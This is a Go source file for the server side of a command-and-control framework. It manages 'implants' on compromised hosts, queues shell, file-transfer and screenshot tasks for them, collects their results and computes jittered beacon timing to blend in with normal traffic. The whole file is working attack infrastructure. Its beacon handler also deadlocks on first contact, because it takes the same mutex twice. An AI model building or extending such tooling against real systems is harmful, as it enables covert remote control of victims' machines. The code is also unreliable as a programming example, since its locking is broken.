// Package beacon implements beacon scheduling, task delivery, and result
// collection for C2 field implants. It provides an in-memory implant/task
// registry with concurrent-safe access and jittered beacon intervals.
package beacon

import (
	crand "crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"log"
	"math/rand"
	"sync"
	"time"
)

// Implant represents a compromised host in the field.
type Implant struct {
	ID             string    `json:"id"`
	Hostname       string    `json:"hostname"`
	IP             string    `json:"ip"`
	OS             string    `json:"os"`
	Arch           string    `json:"arch"`
	FirstSeen      time.Time `json:"first_seen"`
	LastSeen       time.Time `json:"last_seen"`
	Status         string    `json:"status"` // active, inactive, lost
	BeaconInterval int       `json:"beacon_interval"` // seconds
	JitterPercent  int       `json:"jitter_percent"`  // 0-100
	EncryptionKey  string    `json:"encryption_key"`
	Tasks          []*Task   `json:"tasks,omitempty"`
	Results        []*Result `json:"results,omitempty"`
}

// Task represents a command to execute on an implant.
type Task struct {
	ID        string `json:"id"`
	Type      string `json:"type"` // shell, file_upload, file_download, screenshot, etc.
	Command   string `json:"command"`
	Payload   []byte `json:"payload,omitempty"`
	CreatedAt string `json:"created_at"`
	ExpiresAt string `json:"expires_at"`
	Completed bool   `json:"completed"`
}

// Result represents output from an implant task execution.
type Result struct {
	ID        int       `json:"id,omitempty"`
	TaskID    string    `json:"task_id"`
	ImplantID string    `json:"implant_id"`
	Output    string    `json:"output"`
	Error     string    `json:"error"`
	ExitCode  int       `json:"exit_code"`
	Timestamp time.Time `json:"timestamp"`
}

// BeaconRequest represents an implant beacon check-in.
type BeaconRequest struct {
	ImplantID   string `json:"implant_id"`
	Version   string `json:"version"`
	Timestamp string `json:"timestamp"`
	Encrypted bool   `json:"encrypted"`
	Payload   []byte `json:"payload,omitempty"`
}

// BeaconResponse is sent back to implants.
type BeaconResponse struct {
	ImplantID  string  `json:"implant_id"`
	Interval   int     `json:"interval"`
	Tasks      []*Task `json:"tasks,omitempty"`
	Encrypted  bool    `json:"encrypted"`
	Payload    []byte  `json:"payload,omitempty"`
	ServerTime string  `json:"server_time"`
}

// LoopConfig stores beacon loop configuration for an implant.
type LoopConfig struct {
	Interval     time.Duration
	JitterPercent int
	Active       bool
}

// BeaconManager manages implants, tasks, and beacon check-ins.
type BeaconManager struct {
	mu       sync.RWMutex
	implants map[string]*Implant
	tasks    map[string]*Task // taskID -> task (global index)
	results  []*Result
	resultMu sync.Mutex
	resultID int
	loops    map[string]*LoopConfig
	log      *log.Logger
}

// NewBeaconManager creates a new BeaconManager.
func NewBeaconManager() *BeaconManager {
	return &BeaconManager{
		implants: make(map[string]*Implant),
		tasks:    make(map[string]*Task),
		results:  make([]*Result, 0),
		loops:    make(map[string]*LoopConfig),
		log:      log.New(log.Writer(), "[c2-beacon] ", log.LstdFlags),
	}
}

// generateID creates a unique SHA-256-based identifier.
func generateID(parts ...string) string {
	h := sha256.New()
	for _, p := range parts {
		h.Write([]byte(p))
	}
	h.Write([]byte(fmt.Sprintf("%d", time.Now().UnixNano())))
	return hex.EncodeToString(h.Sum(nil))
}

// generateRandomBytes returns n cryptographically random bytes.
func generateRandomBytes(n int) ([]byte, error) {
	b := make([]byte, n)
	if _, err := crand.Read(b); err != nil {
		return nil, err
	}
	return b, nil
}

// RegisterImplant registers a new implant and returns it.
func (bm *BeaconManager) RegisterImplant(hostname, ip, os, arch string) *Implant {
	id := generateID(hostname, ip, os, arch)

	encHash := sha256.Sum256([]byte(id))
	impl := &Implant{
		ID:             id,
		Hostname:       hostname,
		IP:             ip,
		OS:             os,
		Arch:           arch,
		FirstSeen:      time.Now(),
		LastSeen:       time.Now(),
		Status:         "active",
		BeaconInterval: 300, // 5 minutes default
		JitterPercent:  25,
		EncryptionKey:  hex.EncodeToString(encHash[:16]),
		Tasks:          make([]*Task, 0),
		Results:        make([]*Result, 0),
	}

	bm.mu.Lock()
	bm.implants[id] = impl
	bm.mu.Unlock()

	bm.log.Printf("New implant registered: %s (%s) from %s", id, hostname, ip)
	return impl
}

// GetImplant returns an implant by ID, or nil if not found.
func (bm *BeaconManager) GetImplant(id string) (*Implant, bool) {
	bm.mu.RLock()
	defer bm.mu.RUnlock()
	impl, ok := bm.implants[id]
	return impl, ok
}

// ListImplants returns a copy of all registered implants.
func (bm *BeaconManager) ListImplants() []*Implant {
	bm.mu.RLock()
	defer bm.mu.RUnlock()

	out := make([]*Implant, 0, len(bm.implants))
	for _, impl := range bm.implants {
		// Shallow copy with nil-safe slices
		copy := *impl
		if impl.Tasks != nil {
			copy.Tasks = append([]*Task{}, impl.Tasks...)
		}
		if impl.Results != nil {
			copy.Results = append([]*Result{}, impl.Results...)
		}
		out = append(out, &copy)
	}
	return out
}

// AddTask queues a task for delivery to an implant.
func (bm *BeaconManager) AddTask(implantID, taskType, command string, payload []byte) (*Task, error) {
	bm.mu.Lock()
	impl, ok := bm.implants[implantID]
	bm.mu.Unlock()

	if !ok {
		return nil, fmt.Errorf("implant not found: %s", implantID)
	}

	task := &Task{
		ID:        generateID(implantID, command, fmt.Sprintf("%d", time.Now().UnixNano())),
		Type:      taskType,
		Command:   command,
		Payload:   payload,
		CreatedAt: time.Now().UTC().Format(time.RFC3339),
		ExpiresAt: time.Now().Add(time.Hour).UTC().Format(time.RFC3339),
		Completed: false,
	}

	bm.mu.Lock()
	bm.tasks[task.ID] = task
	impl.Tasks = append(impl.Tasks, task)
	bm.mu.Unlock()

	bm.log.Printf("Task %s queued for implant %s: %s %s", task.ID, implantID, taskType, command)
	return task, nil
}

// HandleBeacon processes an implant beacon check-in and returns pending tasks.
func (bm *BeaconManager) HandleBeacon(req *BeaconRequest) (*BeaconResponse, error) {
	bm.mu.Lock()
	impl, ok := bm.implants[req.ImplantID]
	if !ok {
		// Auto-register unknown implants (first contact)
		impl = bm.RegisterImplant("unknown", "0.0.0.0", "unknown", "unknown")
	}

	impl.LastSeen = time.Now()
	impl.Status = "active"

	// Collect pending (uncompleted) tasks
	pending := make([]*Task, 0)
	for _, t := range impl.Tasks {
		if !t.Completed {
			pending = append(pending, t)
		}
	}
	bm.mu.Unlock()

	resp := &BeaconResponse{
		ImplantID:  impl.ID,
		Interval:   impl.BeaconInterval,
		Tasks:      pending,
		Encrypted:  true,
		ServerTime: time.Now().UTC().Format(time.RFC3339),
	}

	return resp, nil
}

// SubmitResult records a task result from an implant and marks the task complete.
func (bm *BeaconManager) SubmitResult(implantID string, result *Result) error {
	bm.mu.Lock()
	_, ok := bm.implants[implantID]
	bm.mu.Unlock()

	if !ok {
		return fmt.Errorf("implant not found: %s", implantID)
	}

	result.ID = 0 // assigned by persistence layer if present
	result.ImplantID = implantID
	result.Timestamp = time.Now().UTC()

	bm.resultMu.Lock()
	bm.resultID++
	result.ID = bm.resultID
	bm.results = append(bm.results, result)
	bm.resultMu.Unlock()

	// Mark the task as completed
	bm.mu.Lock()
	if task, exists := bm.tasks[result.TaskID]; exists {
		task.Completed = true
	}
	// Append to implant's result history
	if impl, exists := bm.implants[implantID]; exists {
		impl.Results = append(impl.Results, result)
	}
	bm.mu.Unlock()

	bm.log.Printf("Result received from implant %s for task %s (exit=%d)", implantID, result.TaskID, result.ExitCode)
	return nil
}

// StartBeaconLoop records the beacon loop configuration for an implant.
// The actual loop is driven by the implant agent; this stores the desired
// interval/jitter so the dashboard and API can report it.
func (bm *BeaconManager) StartBeaconLoop(implantID string, interval time.Duration, jitterPercent int) {
	bm.mu.Lock()
	defer bm.mu.Unlock()
	bm.loops[implantID] = &LoopConfig{
		Interval:      interval,
		JitterPercent: jitterPercent,
		Active:        true,
	}
	bm.log.Printf("Beacon loop started for implant %s: interval=%v jitter=%d%%", implantID, interval, jitterPercent)
}

// StopBeaconLoop stops the beacon loop for an implant.
func (bm *BeaconManager) StopBeaconLoop(implantID string) {
	bm.mu.Lock()
	defer bm.mu.Unlock()
	if cfg, ok := bm.loops[implantID]; ok {
		cfg.Active = false
		bm.log.Printf("Beacon loop stopped for implant %s", implantID)
	}
}

// GetLoopConfig returns the beacon loop configuration for an implant.
func (bm *BeaconManager) GetLoopConfig(implantID string) (*LoopConfig, bool) {
	bm.mu.RLock()
	defer bm.mu.RUnlock()
	cfg, ok := bm.loops[implantID]
	return cfg, ok
}

// JitteredInterval returns a jittered beacon interval based on the implant's
// configured interval and jitter percentage.
func (impl *Implant) JitteredInterval() time.Duration {
	base := time.Duration(impl.BeaconInterval) * time.Second
	if impl.JitterPercent <= 0 {
		return base
	}
	// Jitter: base * (1 +/- jitter/100)
	jitterFloat := float64(base) * (float64(impl.JitterPercent) / 100.0)
	jitter := time.Duration(jitterFloat)
	min := base - jitter
	if min < 0 {
		min = 0
	}
	return min + time.Duration(rand.Int63n(int64(2*jitter+1)))
}

// MarkImplantLost marks implants that haven't been seen within the expected
// interval as "lost". Returns the number of implants marked.
func (bm *BeaconManager) MarkImplantLost() int {
	bm.mu.Lock()
	defer bm.mu.Unlock()

	count := 0
	now := time.Now()
	for _, impl := range bm.implants {
		if impl.Status != "active" {
			continue
		}
		expected := impl.JitteredInterval() * 3 // allow 3 missed beacons
		if now.Sub(impl.LastSeen) > expected {
			impl.Status = "lost"
			count++
		}
	}
	return count
}
